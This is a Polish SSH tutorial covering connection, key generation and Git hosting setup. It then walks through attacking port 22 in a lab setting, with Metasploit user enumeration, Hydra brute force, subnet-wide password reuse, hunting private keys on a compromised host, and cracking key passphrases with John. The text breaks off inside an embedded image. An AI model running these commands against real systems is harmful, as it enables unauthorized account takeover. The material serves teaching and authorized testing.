---
title: "SSH: co to jest, klucze, ataki na port 22 i jak się bronić"
description: "SSH krok po kroku: jak się połączyć, wygenerować klucze i otworzyć tunel, a potem enumeracja, brute force i kradzież kluczy na porcie 22 oraz obrona przed nimi."
image: /ssh.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - openssh
  - ssh-tunneling
featured: true
slug: ssh
keyword: ssh
ai_label: translated
---
**SSH to protokół, który pozwala zdalnie sterować komputerem przez zaszyfrowane połączenie, zwykle na porcie TCP 22.** Tutaj znajdziesz polecenia do użycia na Linuksie, macOS i Windows, potem techniki ataku w laboratorium, w CTF i w autoryzowanych testach, oraz konfiguracje, które je zatrzymują.

## Co to jest SSH i do czego służy?

SSH to skrót od **Secure Shell**, czyli „bezpieczna powłoka”. Daje ci terminal innej maszyny tak, jakbyś siedział tuż przed nią. Zastąpił Telnet, który przesyła wszystko jawnym tekstem, razem z hasłem. Dziś służy też do kopiowania plików, wysyłania kodu na GitHub i przepuszczania innych usług przez zaszyfrowany kanał.

Po drugiej stronie czeka program nasłuchujący, `sshd`, zwykle na porcie TCP 22. Przy każdym połączeniu dzieje się zawsze to samo, w tej kolejności:

![Połączenie SSH: najpierw szyfrowany kanał, potem dowód, kim jesteś](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDU2MiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUd8OzaiBQQyB8IFNlcndlciBTU0gmcXVvdDssICZxdW90OzEgJmd0OyAyIHwgT3R3aWVyYSBwb8WCxIVjemVuaWUgbmEgcG9yY2llIDIyJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFBvZGFqZSBzd29qxIUgd2Vyc2rEmSwgamF3bnltIHRla3N0ZW0mcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUG9rYXp1amUgc3fDs2oga2x1Y3ogcHVibGljem55JnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFV6Z2FkbmlhIGtsdWN6ZSBpIHN6eWZydWplIGthbmHFgiZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBTcHJhd2R6YSwga2ltIGplc3RlxZssIGhhc8WCZW0gYWxibyBrbHVjemVtJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IE90d2llcmEgdGVybWluYWwmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNTYyIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iNTUwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iNTUwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iMTA1LjI1MyIgeT0iODkiIHdpZHRoPSIzNDkuNDk0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4xLiBPdHdpZXJhIHBvxYLEhWN6ZW5pZSBuYSBwb3JjaWUgMjI8L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjEzOCIgeDI9IjQxMCIgeTI9IjEzOCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNzkuNjM3MiIgeT0iMTYyIiB3aWR0aD0iNDAwLjcyNiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gUG9kYWplIHN3b2rEhSB3ZXJzasSZLCBqYXdueW0gdGVrc3RlbTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjExIiB4Mj0iMTUwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMTYuMDM5IiB5PSIyMzUiIHdpZHRoPSIzMjcuOTIzIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBQb2thenVqZSBzd8OzaiBrbHVjeiBwdWJsaWN6bnk8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjI4NCIgeDI9IjE1MCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTA1LjI1MyIgeT0iMzA4IiB3aWR0aD0iMzQ5LjQ5NCIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMzMCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NC4gVXpnYWRuaWEga2x1Y3plIGkgc3p5ZnJ1amUga2FuYcWCPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIzNTciIHgyPSI0MTAiIHkyPSIzNTciIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjkzLjY5NyIgeT0iMzgxIiB3aWR0aD0iMzcyLjYwNiIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQwMyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+NS4gU3ByYXdkemEsIGtpbSBqZXN0ZcWbLCBoYXPFgmVtIGFsYm88L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSI0MjYiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmtsdWN6ZW08L3RleHQ+CiAgPGxpbmUgeDE9IjE0NiIgeTE9IjQ1MyIgeDI9IjQxMCIgeTI9IjQ1MyIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMTc4LjI0OCIgeT0iNDc3IiB3aWR0aD0iMjAzLjUwMyIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjQ5OSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Ni4gT3R3aWVyYSB0ZXJtaW5hbDwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iNTI2IiB4Mj0iMTUwIiB5Mj0iNTI2IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+VHfDs2ogUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5TZXJ3ZXIgU1NIPC90ZXh0Pgo8L3N2Zz4K)

Dwa kroki interesują atakującego. Wersja jest przesyłana przed szyfrowaniem, więc może ją odczytać każdy. A szyfrowanie nic nie daje, jeśli hasło jest słabe albo klucz trafił w złe ręce: prawie wszystkie poniższe ataki przechodzą właśnie przez to miejsce.

### Czym różni się SSH od Telnetu, SFTP, TLS i VPN?

Te nazwy pojawiają się obok siebie, ale każda robi coś innego:

| Nazwa | Do czego służy | Różnica względem SSH |
| --- | --- | --- |
| Telnet | Terminal zdalny, port 23 | Wszystko idzie jawnym tekstem. Jeśli go znajdziesz włączonego, wyłącz go |
| SFTP | Kopiowanie plików | Działa wewnątrz SSH: ten sam port i te same dane logowania |
| TLS (dawny SSL) i HTTPS | Szyfrowanie stron i aplikacji, zwykle na porcie 443 | Chroni ruch programu, nie daje terminala |
| VPN | Podłączenie urządzenia do całej sieci | SSH prowadzi na jedną maszynę albo na jeden port przez tunel |
| RDP | Pulpit zdalny Windows, port 3389 | Pokazuje ekran, SSH tylko tekst |

## Jak połączyć się z serwerem SSH?

Polecenie jest wszędzie takie samo: w terminalu wpisz polecenie ssh, nazwę użytkownika, małpę i adres serwera. Na Windows wystarczy wiersz poleceń albo PowerShell:

```bash
ssh user@server

# Serwer na innym porcie
ssh -p 2222 user@server

# Wykonuje jedno polecenie i kończy
ssh user@server id
```

Za pierwszym razem klient mówi, że nie zna serwera, i pokazuje jego odcisk (kod identyfikujący klucz maszyny). Porównaj go z tym, który podaje administrator serwera, i dopiero potem wpisz `yes`. Jeśli pewnego dnia pojawi się `REMOTE HOST IDENTIFICATION HAS CHANGED`, klucz jest inny: albo serwer został na nowo zainstalowany, albo ktoś się podszywa pod serwer. Zanim usuniesz stary wpis poleceniem `ssh-keygen -R <host>`, sprawdź, co się stało.

### Jak włączyć SSH na Ubuntu?

Zainstaluj i uruchom serwer, bo bez niego nikt się do maszyny Ubuntu nie połączy:

```bash
sudo apt install openssh-server

# Sprawdza konfigurację przed każdym restartem
sudo sshd -t
sudo systemctl restart ssh.service
```

`sshd -t` sprawdza konfigurację: jeśli nie wypisze nic, jest poprawna. Rób to zawsze przed restartem: przy błędzie serwer może się nie uruchomić i jeśli SSH jest twoją jedyną drogą, stracisz dostęp. Konfiguracja znajduje się w `/etc/ssh/sshd_config` oraz w plikach w `/etc/ssh/sshd_config.d/`.

### Jak włączyć SSH na Windows?

Włączysz go w kilku krokach, bo Windows ma już klienta i serwer OpenSSH. Na Windows Server 2025 serwer jest już zainstalowany i wystarczy go uruchomić; w pozostałych wersjach najpierw dodaj funkcję **OpenSSH Server**. Z PowerShella uruchomionego jako administrator:

```powershell
Start-Service sshd
Set-Service -Name sshd -StartupType 'Automatic'
```

Druga linia ustawia start razem z systemem. Do administrowania systemem Windows bez SSH jest też WinRM na porcie 5985.

## Jak wygenerować klucz SSH?

Klucz SSH to para plików, a polecenie ssh-keygen tworzy ją za ciebie. **Prywatny** plik zostaje na twoim komputerze, **publiczny** (ten z końcówką `.pub`) kopiujesz na serwer. Zwykle ten, kto ma klucz prywatny, wchodzi bez znajomości hasła do konta.

```bash
# Tworzy parę kluczy
ssh-keygen -t ed25519

# Kopiuje klucz publiczny na serwer
ssh-copy-id user@server
```

Wybierz `ed25519`: jest krótki i szybki. RSA o 4096 bitach przydaje się tylko w starszych systemach, które nie znają tego typu. Kiedy `ssh-keygen` zapyta o passphrase (hasło chroniące plik), wpisz ją: jeśli ktoś ukradnie plik, musi najpierw ją odgadnąć. `ssh-copy-id` dopisuje klucz publiczny do pliku `~/.ssh/authorized_keys` na serwerze, czyli listy kluczy, które mogą wejść.

W przypadku GitHuba para jest ta sama: wklej zawartość `id_ed25519.pub` w ustawieniach konta, a potem sprawdź:

```bash
ssh -T git@github.com
```

Jeśli przywita cię twoją nazwą użytkownika, działa. Napisze też, że nie oferuje powłoki, i to jest normalne.

### Klucze SSH w Windows: ssh-keygen, PuTTY i PuTTYgen

W Windows najkrótsza droga to PowerShell: `ssh-keygen` już tam jest. Brakuje tylko `ssh-copy-id`, więc klucz publiczny kopiuje się tak:

```powershell
ssh-keygen -t ed25519
type $env:USERPROFILE\.ssh\id_ed25519.pub | ssh user@server "cat >> .ssh/authorized_keys"
```

Jeśli serwer też działa na Windows, a użytkownik jest administratorem, klucz trafia zamiast tego do `C:\ProgramData\ssh\administrators_authorized_keys`. To częsty powód, dla którego „klucz jest dobry, a nie wchodzi”.

**PuTTY** to klient z oknami. **PuTTYgen** to program, który tworzy jego klucze we własnym formacie, z rozszerzeniem `.ppk`. OpenSSH go nie czyta, więc czasem trzeba go przekonwertować. W PuTTYgen wczytaj plik i wyeksportuj go w formacie OpenSSH z menu **Conversions**. Na Linuksie wystarczy jedno polecenie:

```bash
# Z PuTTY do OpenSSH
puttygen key.ppk -O private-openssh -o id_key

# Z OpenSSH do PuTTY
puttygen id_key -o key.ppk
```

Przydaje się też w testach: plik `.ppk` znaleziony we wspólnym folderze to zwykły klucz prywatny.

### Plik ssh config, żeby nie pisać wszystkiego od nowa

Przy wielu serwerach warto mieć plik `~/.ssh/config`. Z tymi wpisami wystarczy napisać `ssh web`:

```text
Host web
    HostName 10.10.10.10
    User admin
    Port 2222
    IdentityFile ~/.ssh/id_ed25519
```

W autoryzowanym teście to jeden z pierwszych plików do przeczytania na przejętej maszynie: pokazuje, dokąd użytkownik może się dostać i jakim kluczem.

### Klucz SSH do GitHub i GitLab

Z kluczem SSH pobierasz i wysyłasz kod bez wpisywania hasła za każdym razem. Utwórz parę, dodaj klucz do agenta (programie, który pamięta otwarte klucze) i wyświetl część publiczną:

```bash
ssh-keygen -t ed25519 -C "you@example.com"

eval "$(ssh-agent -s)"
ssh-add ~/.ssh/id_ed25519

cat ~/.ssh/id_ed25519.pub
```

Skopiuj całą linię i wklej ją na swoim koncie:

- **GitHub**: zdjęcie profilu, **Settings**, **SSH and GPG keys**, **New SSH key**.
- **GitLab**: awatar, **Edit profile**, **Access**, **SSH keys**, **Add new key**.

Potem sprawdź połączenie:

```bash
ssh -T git@github.com
ssh -T git@gitlab.com
```

Jeśli sieć, w której jesteś, blokuje port 22, GitHub odpowiada także na porcie 443. Dopisz te linie do `~/.ssh/config`:

```text
Host github.com
    Hostname ssh.github.com
    Port 443
    User git
```

W teście penetracyjnym jest odwrotnie: klucz znaleziony na serwerze może otworzyć repozytoria firmy. `ssh -T` z tym kluczem pokaże, do którego konta należy, zanim cokolwiek pobierzesz.

## Enumeracja: co mówi port 22

Enumeracja (zbieranie informacji przed atakiem) zaczyna się od banera, czyli linii, którą serwer się przedstawia. Wyniki z `127.0.0.1` na tej stronie pochodzą z naszego serwera laboratoryjnego: OpenSSH 9.6p1 na Ubuntu, nasłuchujący na porcie 2222.

```bash
nc -vn 127.0.0.1 2222
```

```text
SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20
```

Tutaj odczytasz program, wersję i system. Uważaj na końcówkę: Ubuntu i Debian łatają dziury, nie zmieniając numeru OpenSSH. „9.6p1” może być już załatane, więc zanim wpiszesz „podatny” w raporcie, porównaj pełną wersję pakietu z biuletynami bezpieczeństwa dystrybucji.

Potem zapytaj serwer, co akceptuje. Sprawdzisz to [Nmapem](/pl/artykuly/nmap/) i ssh-auditem:

```bash
# Wersja i klucze serwera
nmap -sV -sC -p 22 <IP>

# Czy SSH jest ukryty na innym porcie?
nmap -p- --open <IP>

# Metody logowania dla użytkownika
nmap -p 22 --script ssh-auth-methods --script-args="ssh.user=root" <IP>

# Algorytmy: najpierw prosta lista, potem ocena
nmap -p 22 --script ssh2-enum-algos <IP>
ssh-audit <IP>

# Klucz publiczny serwera
ssh-keyscan -t ed25519 <IP>
```

Odpowiedź, która decyduje o kolejnym kroku, to ta z `ssh-auth-methods`:

```text
| ssh-auth-methods:
|   Supported authentication methods:
|     publickey
|     password
|_    keyboard-interactive
```

- **Jest `password`**: warto spróbować z danymi logowania.
- **Jest tylko `publickey`**: brute force nie ma sensu, trzeba znaleźć klucz.
- **Jest `keyboard-interactive`**: może to być zwykłe hasło albo drugi składnik, a wyjdzie to dopiero przy próbie logowania.

Jeśli `ssh-keyscan` zwraca ten sam klucz pod dwoma adresami, patrzysz na tę samą maszynę albo na dwie kopie tego samego dysku. Stare algorytmy wskazane przez `ssh-audit` idą do raportu, ale same nikogo nie wpuszczą.

### Jak znaleźć prawidłowych użytkowników (CVE-2018-15473)

Do wersji 7.7 włącznie OpenSSH inaczej reaguje na źle sformułowane żądanie, gdy użytkownik istnieje. Z listą nazw wyłapiesz te prawdziwe, bez znajomości żadnego hasła. Metasploit ma gotowy moduł:

```text
msfconsole -q
use auxiliary/scanner/ssh/ssh_enumusers
set RHOSTS 10.10.10.10
set USER_FILE /usr/share/metasploit-framework/data/wordlists/unix_users.txt
run
```

Najpierw dodaj do listy zmyśloną nazwę: jeśli moduł uzna, że ona też istnieje, wynik nic nie znaczy. Na poprawionych wersjach nazwy szuka się gdzie indziej: na stronie, w e-mailach, w metadanych dokumentów.

## Domyślne dane logowania i brute force haseł

Potrzebny jest serwer, który przyjmuje `password`. Zanim zrobisz brute force (czyli zaczniesz próbować haseł jedno po drugim), sprawdź te fabryczne: wystarczy kilka prób i nie zostawiają śladu w postaci błędów.

| System | Użytkownik | Hasło |
| --- | --- | --- |
| Raspberry Pi (stare obrazy) | `pi` | `raspberry` |
| Cisco | `cisco` | `cisco` |
| Testowe maszyny z Linuksem | `root` | `root`, `toor` |

Jeśli nie działa, przejdź na listę. Hydra to typowy wybór, Medusa robi to samo:

```bash
# Jeden użytkownik, wiele haseł
hydra -l admin -P passwords.txt -t 4 ssh://<IP>

# To samo z Medusą
medusa -h <IP> -u admin -P passwords.txt -M ssh -t 4

# Alternatywy
ncrack -p 22 --user root -P passwords.txt <IP>
legba ssh --username admin --password passwords.txt --target <IP>:22
```

Na serwerze laboratoryjnym, z listą trzech haseł, Hydra odpowiada tak:

```text
[2222][ssh] host: 127.0.0.1   login: lab   password: sunshine
1 of 1 target successfully completed, 1 valid password found
```

Trzymaj się `-t 4`: przy większej liczbie równoległych prób wiele serwerów zamyka połączenia, a ty tracisz dobre hasła, nawet o tym nie wiedząc. Przy jednym haśle i wielu użytkownikach (`-L users.txt -p`) mówimy o password spraying, który nie blokuje pojedynczych kont.

Nowe wersje OpenSSH mają też automatyczny hamulec, **PerSourcePenalties**: na chwilę odrzucają adres, który za dużo się myli, bez żadnej konfiguracji. Wersja 9.6 w naszym laboratorium jeszcze go nie ma. Jeśli nagle serwer przestaje odpowiadać tylko tobie, przyczyną często jest właśnie to albo fail2ban.

### To samo hasło na innych maszynach

Znalezione dane logowania sprawdź na reszcie sieci objętej testem: administratorzy często używają tego samego hasła.

```bash
crackmapexec ssh <SUBNET> -u admin -p <PASSWORD> --continue-on-success
```

Znak `[+]` pokazuje, gdzie hasło działa. CrackMapExec nie jest już rozwijany: jego następcą jest NetExec, a polecenie zaczyna się od `netexec`. Stare maszyny Unix mogą sobie ufać nawet bez hasła, przez rlogin na porcie 513.

## Ukradzione klucze prywatne: znaleźć, otworzyć, użyć

Kiedy serwer przyjmuje tylko klucze, szukasz klucza. Znajdziesz je w prywatnych folderach, w kopiach zapasowych, w repozytoriach Git i w otwartych udziałach, na przykład na FTP z dostępem anonimowym. Jeśli masz już powłokę na maszynie:

```bash
find / -name authorized_keys 2>/dev/null
find / -name "id_*" 2>/dev/null

# Pliki o dowolnej nazwie z kluczem prywatnym
grep -lr "PRIVATE KEY" /home /root /opt /var 2>/dev/null
```

SSH-KeyHunter automatyzuje to szukanie. Mając klucz, sprawdź, czy jest zabezpieczony, a potem go użyj:

```bash
chmod 600 id_rsa

# Wypisuje klucz publiczny tylko bez passphrase
ssh-keygen -y -P '' -f id_rsa

ssh -i id_rsa user@server
```

`ssh-keygen -y` wypisuje klucz publiczny, gdy prywatny jest bez hasła; w przeciwnym razie odpowiada `incorrect passphrase supplied`. Na końcu klucza publicznego często jest komentarz z nazwą użytkownika i komputera: to dobra podpowiedź co do nazwy użytkownika do sprawdzenia. Bez `chmod 600` klient ignoruje klucz, bo inni użytkownicy mogliby go odczytać:

```text
Permissions 0644 for 'id_lab' are too open.
This private key will be ignored.
```

Jeśli jest passphrase, próbuje się ją odgadnąć na swoim komputerze, nie dotykając serwera:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

`ssh2john` zamienia klucz w hash (odcisk, z którego można tylko próbować odtworzyć hasło), a John porównuje go z listą. Przy długiej, losowej passphrase nie uda ci się jej złamać, a żaden dziennik serwera cię nie odnotuje.

### Od klucza do roota: pełny łańcuch

W CTF port 22 jest prawie zawsze drugim krokiem, a nie pierwszym:

![Typowy łańcuch z CTF: klucz leży gdzie indziej, SSH otwiera drzwi, sudo daje roota](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDYyMyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90OyEgQW5vbmltb3d5IEZUUCB8IFcga29waWFjaCB6YXBhc293eWNoIGplc3Qga2x1Y3ogcHJ5d2F0bnkmcXVvdDssICZxdW90OyEgUGFzc3BocmFzZSB8IEpvaG4gem5hamR1amUgasSFIG5hIGxpxZtjaWUgc8WCw7N3JnF1b3Q7LCAmcXVvdDshIERvc3TEmXAgU1NIIHwgS2x1Y3ogb3R3aWVyYSBzZXNqxJkgend5a8WCZWdvIHXFvHl0a293bmlrYSZxdW90OywgJnF1b3Q7ISDFuWxlIHNrb25maWd1cm93YW55IHN1ZG8gfCBOaWVncm/Fum55IHByb2dyYW0gZHppYcWCYSBqYWtvIHJvb3QmcXVvdDssICZxdW90OyEgUm9vdCB8IFRlbiBwcm9ncmFtIG90d2llcmEgcG93xYJva8SZJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjYyMyIgZmlsbD0iIzZiMDAwMSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNCIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSI2MiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+MS4gQW5vbmltb3d5IEZUUDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5XIGtvcGlhY2ggemFwYXNvd3ljaCBqZXN0IGtsdWN6IHByeXdhdG55PC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDciIHgyPSIyODAiIHkyPSIxNDUiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSIxNDciIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg1IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4yLiBQYXNzcGhyYXNlPC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iMjExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5Kb2huIHpuYWpkdWplIGrEhSBuYSBsacWbY2llIHPFgsOzdzwvdGV4dD4KICA8bGluZSB4MT0iMjgwIiB5MT0iMjMwIiB4Mj0iMjgwIiB5Mj0iMjY4IiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvd1JlZCkiLz4KICA8cmVjdCB4PSIyNCIgeT0iMjcwIiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjMwOCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyNCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmMDEwMyI+My4gRG9zdMSZcCBTU0g8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzQiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPktsdWN6IG90d2llcmEgc2VzasSZIHp3eWvFgmVnbyB1xbx5dGtvd25pa2E8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM1MyIgeDI9IjI4MCIgeTI9IjM5MSIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjM5MyIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQge